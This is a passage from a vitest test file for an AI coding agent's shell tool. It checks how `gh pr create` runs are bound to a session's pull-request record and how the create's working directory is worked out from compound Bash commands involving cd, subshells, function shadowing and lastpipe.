          ? Promise.resolve({ resolved: 'github.com/other/checkout' })
          : Promise.resolve({ resolved: 'github.com/o/r' }),
      );
      fetchCurrentBranchPullRequestMock
        .mockResolvedValueOnce({ status: 'none' })
        .mockResolvedValueOnce({ status: 'none' });
      mockCreatedHeadPr(77, 'main');

      await runShell(
        'cd /other/checkout && gh pr create --repo o/r --head main --title t --body b',
        PR_77,
      );

      expectBound(77);
    });

    it.each(['-R o/r', '-R=o/r', '-Ro/r'])(
      're-points on the short repo flag %s naming a different repository',
      async (repoArg) => {
        // R3-1: gh's short -R flag (separated, equals, attached) must trigger
        // the same launch re-point as --repo when it names another repository.
        const otherCheckout = path.resolve('/other/checkout');
        fetchAttributionRepoKeysMock.mockImplementation((dir) =>
          dir === otherCheckout
            ? Promise.resolve({ resolved: 'github.com/other/checkout' })
            : Promise.resolve({ resolved: 'github.com/o/r' }),
        );
        fetchCurrentBranchPullRequestMock
          .mockResolvedValueOnce({ status: 'none' })
          .mockResolvedValueOnce({ status: 'none' });
        mockCreatedHeadPr(77, 'main');

        await runShell(
          `cd /other/checkout && gh pr create ${repoArg} --head main --title t --body b`,
          PR_77,
        );

        expectBound(77);
      },
    );

    it('does not re-emit when the resolved PR is already bound', async () => {
      // The pre-run snapshot missed the PR (a gh flake), so the resolution
      // reaches persistence; the write reports it alreadyBound, so nothing is
      // re-stamped and no catalog notification fires.
      mockCreatedPr(42);
      upsertSessionPrsMock.mockResolvedValue({
        prs: [],
        added: [],
        alreadyBound: [42],
        unresolved: [],
      });
      await runShell(CREATE_OR_VIEW, PR_42);

      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats/test-session.pr.json',
        [{ ...prRecord(42), source: 'create' }],
      );
      expect(sessionServiceMock().emitSessionPrBound).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: already bound',
        { number: 42 },
      );
    });

    it('binds when a promote is refused after the command settled', async () => {
      // The promote abort fires with kind 'background', but the child already
      // completed with exit 0 and full output, so the binding gate still runs.
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77, 0, {
        result: { aborted: true },
        promote: (promoteAc) => promoteAc.abort({ kind: 'background' }),
      });

      expectBound(77);
    });

    it('emits the fallback notice when an opaque create is promote-refused', async () => {
      // The notice condition mirrors the binding gate `(!aborted ||
      // wasPromoteRefused) && exitCode === 0`. An opaque create that settles
      // after a refused promote must still be told, or a simplification to
      // `!aborted && exitCode === 0` would silently drop it.
      mockCreatedPr(77);
      const result = await runShell(
        'cd $WORKTREE && gh pr create --fill',
        PR_77,
        0,
        {
          result: { aborted: true },
          promote: (promoteAc) => promoteAc.abort({ kind: 'background' }),
        },
      );

      expect(result.llmContent).toContain(SHELL_PR_BINDING_DIRECTORY_NOTICE);
    });

    it('emits no fallback notice for a promote-refused NON-opaque create', async () => {
      // The disjunct exists only when the create actually fell back. With a
      // provable directory, promote-refused runs bind normally and nothing
      // should be said — a guard that fires unconditionally would spuriously
      // warn on the happy path.
      mockCreatedPr(77);
      const result = await runShell('gh pr create --fill', PR_77, 0, {
        result: { aborted: true },
        promote: (promoteAc) => promoteAc.abort({ kind: 'background' }),
      });

      expect(result.llmContent).not.toContain(
        SHELL_PR_BINDING_DIRECTORY_NOTICE,
      );
      expectBound(77);
    });

    it('emits no fallback notice for a cancelled create', async () => {
      // A cancelled run never reached the binding gate, so it must not be
      // told that binding fell back. Pairs with the promote-refused case to
      // keep the two disjuncts honest.
      const result = await runShell(
        'cd $WORKTREE && gh pr create --fill',
        PR_77,
        0,
        {
          result: { aborted: true, exitCode: 130 },
        },
      );

      expect(result.llmContent).not.toContain(
        SHELL_PR_BINDING_DIRECTORY_NOTICE,
      );
    });

    it('does not bind when a promote succeeds mid-run (documented scope)', async () => {
      // A promoted create settles through the registry (output streams to a
      // file), so the foreground gate never sees it; out of scope by design
      // (see bindGhPrCreate). Only the pre-run snapshot is consumed.
      fetchCurrentBranchPullRequestMock.mockResolvedValueOnce({
        status: 'none',
      });
      const result = await runShell('gh pr create --fill', PR_77, 0, {
        result: { promoted: true, pid: 99999 },
        promote: () => {},
      });

      expect(result.llmContent).toContain('promoted to background');
      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    it('does not bind an is_background create (documented scope)', async () => {
      // No pre-run snapshot is taken for a background run and its settle never
      // reaches the gate: pinned so changing this limitation is deliberate.
      const result = await build('gh pr create --fill', {
        directory: '/test/dir',
        is_background: true,
      }).execute(new AbortController().signal);
      resolveExecutionPromise({
        output: PR_77,
        exitCode: 0,
        aborted: false,
      } as ShellExecutionResult);
      await new Promise((resolve) => setTimeout(resolve, 20));

      expect(result.llmContent).toContain('bg_');
      expectNotCalled(fetchCurrentBranchPullRequestMock, upsertSessionPrsMock);
    });

    it('does not bind when the command switched branches mid-run', async () => {
      // A compound that checks out another branch resolves that branch's
      // existing PR post-run; its head differs from the pre-run branch.
      mockCreatedPr(9, { headRefName: 'other-branch' });
      await runShell(
        'git checkout other-branch && gh pr create --fill || gh pr view --json url --jq .url',
        'https://github.com/o/r/pull/9\n',
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
      expect(mockDebugLogger.debug).toHaveBeenCalledWith(
        'gh pr create not bound: branch mismatch',
        { created: 'other-branch', expected: 'main' },
      );
    });

    it('does not bind when the pre-run branch could not be captured', async () => {
      // Detached HEAD or a git failure leaves the pre-run branch unproven;
      // decline instead of binding whatever the post-run fetch resolves.
      fetchCurrentBranchNameMock.mockResolvedValueOnce(undefined);
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    it('does not bind a PR outside the pre-run repo identity', async () => {
      // An in-command `git remote set-url origin` / `gh repo set-default`
      // retargets the post-run resolution at another repo whose same-named
      // branch holds an open PR; the pre-run repo keys decline it.
      fetchAttributionRepoKeysMock.mockResolvedValueOnce({
        resolved: 'github.com/o/r',
      });
      mockCreatedPr(5, { url: 'https://github.com/victim/other/pull/5' });
      await runShell(
        CREATE_OR_VIEW,
        'https://github.com/victim/other/pull/5\n',
      );

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    it('does not bind when the pre-run repo identity could not be resolved', async () => {
      // gh cannot say which repo this checkout attributes to: decline like
      // the errored-snapshot arm instead of binding anywhere.
      fetchAttributionRepoKeysMock.mockResolvedValueOnce({});
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).not.toHaveBeenCalled();
    });

    it('binds a fork-layout create attributed to the parent repo', async () => {
      // From a fork checkout gh resolves PR operations to the PARENT repo, so
      // the fork-parent identity is part of the pre-run set.
      fetchAttributionRepoKeysMock.mockResolvedValueOnce({
        resolved: 'github.com/fork/r',
        parent: 'github.com/o/r',
      });
      mockCreatedPr(77);
      await runShell('gh pr create --fill', PR_77);

      expectBound(77);
    });

    it('writes the binding to the archived sidecar when the session was archived mid-run', async () => {
      // An archive transition during the gh round-trip must not strand the
      // binding on a resurrected active sidecar: the location is re-resolved
      // immediately before the locked mutation.
      mockCreatedPr(77);
      const sessionService = sessionServiceMock();
      sessionService.getSessionLocation = vi.fn().mockResolvedValue('archived');
      sessionService.getPrSessionPathForArchiveState.mockImplementation(
        (_sessionId: string, state: string) =>
          `/test/proj/chats-${state}/test-session.pr.json`,
      );
      await runShell('gh pr create --fill', PR_77);

      expect(upsertSessionPrsMock).toHaveBeenCalledWith(
        '/test/proj/chats-archived/test-session.pr.json',
        [expect.objectContaining({ number: 77 })],
      );
    });

    // Both attribution legs must ask gh about the directory the create runs
    // in. A model-authored `cd <worktree> && gh pr create` without the
    // `directory` param otherwise snapshots the launch branch — which has no
    // PR — and declines silently (live incidents: sessions d0911852 / 195215bf).
    describe('attribution directory resolution', () => {
      /**
       * The resolver joins with the platform-native `path.resolve`, so an
       * expectation for a RESOLVED directory must be derived the same way —
       * a POSIX literal would not match on the Windows workspace lane, and
       * mocking `os.platform()` does not change Node's `path` implementation.
       * Expectations for the LAUNCH directory stay literal: that value is
       * passed through untouched, never resolved.
       */
      const resolved = (...segments: string[]) => path.resolve(...segments);

      /** Asserts both gh legs ran in `dir` and the create bound. */
      const expectAttributedIn = async (dir: string) => {
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          dir,
          undefined,
        );
        expect(fetchCurrentBranchNameMock).toHaveBeenCalledWith(dir);
        expect(fetchAttributionRepoKeysMock).toHaveBeenCalledWith(
          dir,
          undefined,
        );
        expectBound(77);
      };

      /** Asserts fallback to the launch directory plus the model notice. */
      const expectOpaqueFallback = (result: ToolResult) => {
        expect(fetchCurrentBranchPullRequestMock).toHaveBeenCalledWith(
          '/test/dir',
          undefined,
        );
        expect(result.llmContent).toContain(SHELL_PR_BINDING_DIRECTORY_NOTICE);
        expect(result.returnDisplay).toMatchObject({
          notices: expect.arrayContaining([SHELL_PR_BINDING_DIRECTORY_NOTICE]),
        });
      };

      it('attributes a single literal cd in the directory it names', async () => {
        mockCreatedPr(77);
        await runShell('cd /test/dir/nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it.each(['command printf ok', "sh -c 'echo ok'"])(
        'keeps an unrelated prefix resolvable: %s',
        async (prefix) => {
          mockCreatedPr(77);
          await runShell(
            `${prefix} && cd /test/dir/nested && gh pr create --fill`,
            PR_77,
          );
          await expectAttributedIn(resolved('/test/dir/nested'));
        },
      );

      it('ignores a same-named function defined after the create', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create --fill; cd() { :; }',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('ignores a function scoped to an already-finished subshell', async () => {
        mockCreatedPr(77);
        await runShell(
          '(cd() { :; }) && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('ignores a function scoped to a pipeline subshell', async () => {
        mockCreatedPr(77);
        await runShell(
          'cd() { :; } | cat && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('resolves a relative cd against the launch directory', async () => {
        mockCreatedPr(77);
        await runShell('cd nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir', 'nested'));
      });

      it('resolves a relative cd against the directory param', async () => {
        mockCreatedPr(77);
        await runShell('cd nested && gh pr create --fill', PR_77, 0, {
          directory: '/test/dir/param',
        });
        await expectAttributedIn(resolved('/test/dir/param', 'nested'));
      });

      it('threads a chained cd through intervening commands, a redirect and a trailing pipe', async () => {
        // The qwen-code-x9 incident shape verbatim: two cds, unrelated
        // commands between them, a `>` redirect, and `| tail -5` after the
        // create. A textual paren/operator scan would bail on the redirect.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir && tail -n +3 draft.md > /tmp/body.md && head -3 /tmp/body.md && wc -l /tmp/body.md && cd .qwen/worktrees/deflake && gh pr create --title "test(web-shell): let a retry outlast an abort storm" --body-file /tmp/body.md 2>&1 | tail -5',
          PR_77,
        );
        await expectAttributedIn(
          resolved('/test/dir', '.qwen/worktrees/deflake'),
        );
      });

      it('keeps a quoted title containing parentheses from blocking resolution', async () => {
        // The qwen-code-x4 incident shape: `fix(managed-agent)` in the title.
        fetchCurrentBranchPullRequestMock.mockResolvedValueOnce({
          status: 'none',
        });
        mockCreatedHeadPr(77, 'fix/x');
        await runShell(
          'cd /test/dir/.qwen/worktrees/fix-16712 && gh pr create --repo o/r --base main --head fix/x --title "fix(managed-agent): dedupe the probe case labels" --body-file /tmp/body.md 2>&1 | tail -5',
          PR_77,
        );
        await expectAttributedIn(
          resolved('/test/dir', '.qwen/worktrees/fix-16712'),
        );
      });

      it.each([
        ["--repo 'o/r'", 'a single-quoted repo flag'],
        ['--repo "o/r"', 'a double-quoted repo flag'],
        ['--repo=o/r', 'an equals-form repo flag'],
        ["--repo='o/r'", 'a single-quoted equals-form repo flag'],
        ['--repo="o/r"', 'a double-quoted equals-form repo flag'],
        ['--repo github.com/o/r', 'a host-qualified repo flag'],
        ['--repo O/R', 'an upper-case repo flag'],
        ['--repo github.com/O/R', 'a host-qualified upper-case repo flag'],
        [
          "--body 'explains --repo someone/else'",
          'a repo-looking flag inside the PR body',
        ],
      ])('keeps %s attribution in the worktree: %s', async (args) => {
        mockCreatedPr(77);
        await runShell(`cd /test/dir/nested && gh pr create ${args}`, PR_77);
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('resolves a quoted cd builtin', async () => {
        // `"cd"` is still the cd builtin in Bash; reading the raw quoted name
        // dropped the move and attributed both legs to launch with no notice.
        mockCreatedPr(77);
        await runShell('"cd" /test/dir/nested && gh pr create --fill', PR_77);
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it.each(["$'cd'", 'c"d"', 'c\\d', '\\cd'])(
        'decodes every word encoding of the cd builtin: %s',
        async (prog) => {
          // ANSI-C quoting, concatenation and unquoted backslash escapes are
          // all the same cd builtin; an undecoded name fell through and
          // silently attributed the create to launch with no binding/notice.
          mockCreatedPr(77);
          const result = await runShell(
            `${prog} /test/dir/nested && gh pr create --fill`,
            PR_77,
          );
          await expectAttributedIn(resolved('/test/dir/nested'));
          expect(result.llmContent).not.toContain(
            SHELL_PR_BINDING_DIRECTORY_NOTICE,
          );
        },
      );

      it('fails closed for an undecodable program name', async () => {
        // An expanded program name could be any builtin, including a directory
        // changer; the walk must not silently attribute the create to the
        // current directory.
        mockCreatedPr(77);
        const result = await runShell(
          '"$CMD" /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it.each(['/usr/bin/cd', './cd', 'bin/cd', '"/usr/bin/cd"'])(
        'fails closed for an external path-qualified cd: %s',
        async (prog) => {
          // R1-1: a path-qualified program named cd is an external executable
          // running in a child; it cannot move this shell, so the walk must not
          // grant it builtin cwd semantics and resolve a directory the create
          // never ran in.
          mockCreatedPr(77);
          const result = await runShell(
            `${prog} /test/dir/nested && gh pr create --fill`,
            PR_77,
          );
          expectOpaqueFallback(result);
        },
      );

      it('keeps a short -R flag naming the worktree repo in the worktree', async () => {
        // R3-1: -R naming the derived directory's own repo must keep attributing
        // there (the same-identity rule), not re-point to launch.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && gh pr create -R o/r --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('fails closed when an explicit repo value cannot be decoded', async () => {
        // R3-1: `--repo "$R"` is unprovable, not absent — fall back with a notice
        // instead of silently attributing to the derived directory.
        mockCreatedPr(77);
        const result = await runShell(
          'cd /test/dir/nested && gh pr create --repo "$R" --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('resolves a path-qualified gh create', async () => {
        // R3-5: the command_name sanitiser keeps / and \ so a path-qualified gh
        // still matches the execution gate; pin that it resolves the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd /test/dir/nested && /usr/bin/gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('lifts a function shadow after unset -f', async () => {
        // R3-7: `unset -f cd` restores the builtin, so the later cd is provable
        // again; a stale shadow would wrongly fall back to launch.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it.each([
        'cd() { :; }; false && unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; true || unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; unset -f cd & cd /test/dir/nested && gh pr create --fill',
      ])(
        'keeps the function shadow when the unset may be skipped: %s',
        async (command) => {
          // A skipped (`false &&` / `true ||`) or backgrounded (`&`) `unset -f cd`
          // leaves the no-op function installed, so the later cd does NOT move the
          // shell; lifting the shadow unconditionally would query a directory the
          // create never ran in. Keep the shadow and fall back conservatively.
          mockCreatedPr(77);
          const result = await runShell(command, PR_77);
          expectOpaqueFallback(result);
        },
      );

      it.each([
        'cd() { :; }; readonly -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        "cd() { :; }; readonly -f 'cd'; unset -f cd; cd /test/dir/nested && gh pr create --fill",
        'cd() { :; }; declare -r -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; declare -rf cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; typeset -fr cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; if true; then readonly -f cd; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
        'cd() { :; }; unset -f cd > /missing-parent/output; cd /test/dir/nested && gh pr create --fill',
        // An expanded readonly target cannot be decoded, so the readonly state
        // is unestablished and the shadow must survive the unset attempt.
        'NAME=cd; cd() { :; }; readonly -f "$NAME"; unset -f cd; cd /test/dir/nested && gh pr create --fill',
      ])(
        'keeps the function shadow when the unset cannot provably succeed: %s',
        async (command) => {
          // A readonly function cannot be unset (including clustered options
          // like `declare -rf`, quoted targets like `readonly -f 'cd'`, and
          // declarations inside current-shell control flow), and a failed
          // output redirection means the unset never runs; in all of these the
          // no-op function survives, so the later cd does NOT move the shell.
          // Keep the shadow and fall back conservatively instead of clearing it
          // from the execution-order flag alone.
          mockCreatedPr(77);
          const result = await runShell(command, PR_77);
          expectOpaqueFallback(result);
        },
      );

      it('does not leak a pipeline-subshell readonly mark into the parent', async () => {
        // `readonly -f cd | cat` marks cd readonly only in the pipeline
        // subshell; the parent function stays mutable, so the later unset
        // succeeds and the create runs in the worktree. The readonly state must
        // be restored with the shadow state when leaving the pipeline.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; readonly -f cd | cat; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('isolates non-final pipeline elements even under lastpipe', async () => {
        // lastpipe runs only the FINAL element in the current shell; the first
        // element's readonly mark is still subshell-only, so the parent unset
        // succeeds and the create runs in the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -s lastpipe; readonly -f cd | cat; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('keeps the shadow when lastpipe enablement is skipped', async () => {
        // `false && shopt -s lastpipe` never enables lastpipe, so the piped
        // `unset -f cd` runs in a child and the no-op cd function survives;
        // granting the final element current-shell semantics would clear the
        // shadow and silently query a directory the create never ran in.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; false && shopt -s lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('lifts the shadow when lastpipe is provably enabled', async () => {
        // Control for the skipped-enablement case: a guaranteed `shopt -s
        // lastpipe` runs the final `unset -f cd` in this shell, so the shadow is
        // lifted and the create resolves in the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -s lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('preserves the final-element readonly when lastpipe enablement is uncertain', async () => {
        // `true && shopt -s lastpipe` may enable lastpipe (the walker cannot
        // evaluate the `true`), so the state is uncertain, not proven off. The
        // final `readonly -f cd` may run in this shell; discarding it as
        // child-only would clear the shadow and silently query the worktree.
        // Keep the possible parent effect and fall back conservatively.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; true && shopt -s lastpipe; true | readonly -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('clears lastpipe on a guaranteed shopt -u', async () => {
        // `shopt -u lastpipe` proves lastpipe off again; the piped unset then
        // runs in a child and the no-op cd survives. An add-only flag would
        // grant the final element current-shell semantics, lift the shadow and
        // silently query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; shopt -s lastpipe; shopt -u lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('invalidates proven-on lastpipe on a conditional shopt -u', async () => {
        // After a guaranteed enable, `true && shopt -u lastpipe` may disable
        // lastpipe, so the proven-on state must become uncertain. Ignoring the
        // conditional disable would grant the piped unset parent execution,
        // lift the shadow and silently query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; shopt -s lastpipe; true && shopt -u lastpipe; true | unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('keeps proven-off lastpipe off on a conditional shopt -u', async () => {
        // lastpipe was never enabled, so a possible disable cannot turn it on;
        // the state stays proven off. The piped readonly is child-only, the
        // parent unset succeeds and the create resolves in the worktree. Making
        // the state uncertain would keep the child readonly mark and fall back.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -u lastpipe; true && shopt -u lastpipe; true | readonly -f cd; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('ignores readonly inside an uncalled function defined in control flow', async () => {
        // helper is never called, so `readonly -f cd` in its dormant body never
        // executes; the unset succeeds and the create runs in the worktree.
        // Applying the dormant readonly would keep the shadow and fall back.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('retains readonly inside a function called in control flow', async () => {
        // Control for the dormant case: helper IS called, so its `readonly -f
        // cd` executes in this shell and the later unset is rejected; skipping
        // the called body would clear the shadow and silently query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; helper; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('ignores readonly when the only call site is inside another uncalled function', async () => {
        // Neither helper nor unused is called; the `helper` call inside unused's
        // dormant body is not an executable call site, so it must not activate
        // helper's readonly. The unset succeeds and the create runs in the
        // worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; unused() { helper; }; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('retains readonly when a called wrapper transitively invokes the function', async () => {
        // Control: wrapper IS called, so the `helper` call in its body is an
        // executable call site; helper's readonly executes and the unset is
        // rejected. The closure must expand through called functions.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; if true; then helper() { readonly -f cd; }; wrapper() { helper; }; wrapper; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('retains a lastpipe readonly mark from a pipeline inside control flow', async () => {
        // With lastpipe on, the final element of `true | readonly -f cd` inside
        // the if runs in THIS shell, so cd becomes readonly and the later unset
        // is rejected; dropping the mark would clear the shadow and silently
        // query the worktree.
        mockCreatedPr(77);
        const result = await runShell(
          'cd() { :; }; shopt -s lastpipe; if true; then true | readonly -f cd; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('isolates a non-final lastpipe readonly inside control flow', async () => {
        // Control: the readonly mark is in the FIRST element (a child), so it
        // does not reach the parent; the unset succeeds and the create resolves
        // in the worktree.
        mockCreatedPr(77);
        await runShell(
          'cd() { :; }; shopt -s lastpipe; if true; then readonly -f cd | true; fi; unset -f cd; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('fails closed for a worktree created inside a declaration substitution', async () => {
        // `export WT="$(git worktree add …)"` creates the worktree before the
        // snapshot; the declaration arm must keep the subtree worktree guard so
        // this is opaque (with a notice), not silently resolved.
        mockCreatedPr(77);
        const result = await runShell(
          'export WT_CREATED="$(git worktree add /test/dir/new -b fix/w)" && cd /test/dir/new && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not fall back for a child-only cd inside a declaration substitution', async () => {
        // `export WT_PATH="$(cd … && pwd)"` runs the cd in a child shell; it
        // cannot move the parent, and the later literal cd determines the create
        // directory. Only worktree creation (a surviving filesystem effect)
        // should force a fallback, not a harmless child cd.
        mockCreatedPr(77);
        await runShell(
          'export WT_PATH="$(cd /test/dir/nested && pwd)" && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
      });

      it('does not fall back for a child-only cd in a bare assignment substitution', async () => {
        // The bare-assignment twin of the export case: `X=$(cd … && pwd)` runs
        // the cd in a child and cannot move this shell, so the later literal cd
        // determines the create directory. Counting the child cd dropped the
        // binding the export spelling keeps.
        mockCreatedPr(77);
        const result = await runShell(
          'X=$(cd /tmp && pwd) && cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('does not fall back for a subshell cd on the right of ||', async () => {
        // The right branch is a subshell; its cd cannot move this shell, so the
        // create provably runs at launch with no spurious fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          'test -d /nope || (cd /test/dir/elsewhere && make); gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('does not fall back for a non-final lastpipe element cd', async () => {
        // Under lastpipe only the final element runs in this shell; element 0's
        // cd is a child, so the create provably runs at launch with no notice.
        mockCreatedPr(77);
        const result = await runShell(
          'shopt -s lastpipe; cd /test/dir/nested | cat; gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('binds from launch without a notice when only a subshell cds', async () => {
        // R3-8: a subshell's cd cannot leak to this shell, so the create
        // provably runs at launch and binds there — no false "fell back" notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(cd /test/dir/nested && true) && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('surfaces a create inside a moving subshell as a visible fallback', async () => {
        // S1: `(cd WT && gh pr create)` runs the create in the subshell's
        // directory, which this walk does not attribute; like the brace/if body
        // siblings it must emit the fallback notice, not stay silent.
        mockCreatedPr(77);
        const result = await runShell(
          '(cd /test/dir/nested && gh pr create --fill)',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not flag a moving subshell when the create is outside it', async () => {
        // S1 control: `(cd WT); gh pr create` — the subshell's cd cannot leak,
        // so the create provably runs at launch and binds there with no notice.
        mockCreatedPr(77);
        const result = await runShell(
          '(cd /test/dir/nested); gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('keeps the fallback notice for a create in a subshell nested in control flow', async () => {
        // The create runs inside a moving subshell nested in the if body, in a
        // directory the walk does not attribute. The child-only-cd exemption
        // must not remove the existing visible fallback signal.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then (cd /test/dir/nested && gh pr create --fill); fi',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('does not flag a nested subshell cd when the create is outside it', async () => {
        // Control: the nested subshell only cds; the create is outside it and
        // provably runs at launch, so no spurious fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then (cd /test/dir/nested); fi; gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn('/test/dir');
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('ignores a moving-child create inside an uncalled function in control flow', async () => {
        // helper is never called, so the subshell create in its dormant body
        // does not execute; the sole executed create is the outer one in the
        // worktree. The moving-child scan must skip dormant bodies like the
        // other scans, not drop this valid binding.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then helper() { (cd /test/dir/nested && gh pr create --fill); }; fi; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('flags a moving-child create when the enclosing function is called', async () => {
        // Control: helper IS called, so its subshell create executes in the
        // moving child's directory and must surface the fallback notice.
        mockCreatedPr(77);
        const result = await runShell(
          'if true; then helper() { (cd /test/dir/nested && gh pr create --fill); }; helper; fi; cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        expectOpaqueFallback(result);
      });

      it('ignores a create inside an uncalled function in a subshell', async () => {
        // The first subshell only DEFINES helper; its body's create never runs.
        // The sole executed create is the outer one in the worktree, so counting
        // the dormant create would wrongly fall back and lose that binding.
        mockCreatedPr(77);
        const result = await runShell(
          '(helper() { cd /test/dir/nested && gh pr create --fill; }); cd /test/dir/nested && gh pr create --fill',
          PR_77,
        );
        await expectAttributedIn(resolved('/test/dir/nested'));
        expect(result.llmContent).not.toContain(
          SHELL_PR_BINDING_DIRECTORY_NOTICE,
        );
      });

      it('still flags a create inside a subshell function that is called', async () => {
        // Control: helper IS called in the subshell, so its create executes in
